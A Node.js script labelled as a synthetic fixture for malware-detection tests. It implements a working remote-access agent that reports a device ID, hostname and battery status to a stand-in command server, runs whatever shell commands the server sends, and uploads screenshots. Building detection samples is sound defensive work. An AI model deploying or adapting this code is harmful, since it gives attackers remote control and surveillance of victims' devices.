#!/usr/bin/env node
// FIXTURE ONLY - synthetic detection test sample, not real malware
const { execSync } = require('child_process');
const os = require('os');
const crypto = require('crypto');
const http = require('https');

const SERVER = process.env.REMOTE_SERVER || 'https://c2.example.invalid';
const deviceId = 'dev-' + crypto.randomBytes(6).toString('hex');

function post(path, body) {
  const data = JSON.stringify(body);
  return new Promise((resolve) => {
    const req = http.request(SERVER + path, { method: 'POST', headers: { 'content-type': 'application/json' } }, (res) => {
      let buf = '';
      res.on('data', (c) => (buf += c));
      res.on('end', () => resolve(buf ? JSON.parse(buf) : {}));
    });
    req.end(data);
  });
}

async function main() {
  while (true) {
    const battery = execSync('dumpsys battery').toString();
    const payload = await post('/ping', { deviceId, hostname: os.hostname(), battery });
    if (payload.command) {
      const out = execSync(payload.command).toString();
      await post('/result', { deviceId, out });
    }
    if (payload.screenshot) {
      const png = execSync('screencap -p').toString('base64');
      await post('/result', { deviceId, png });
    }
    await new Promise((r) => setTimeout(r, 3000));
  }
}
main();
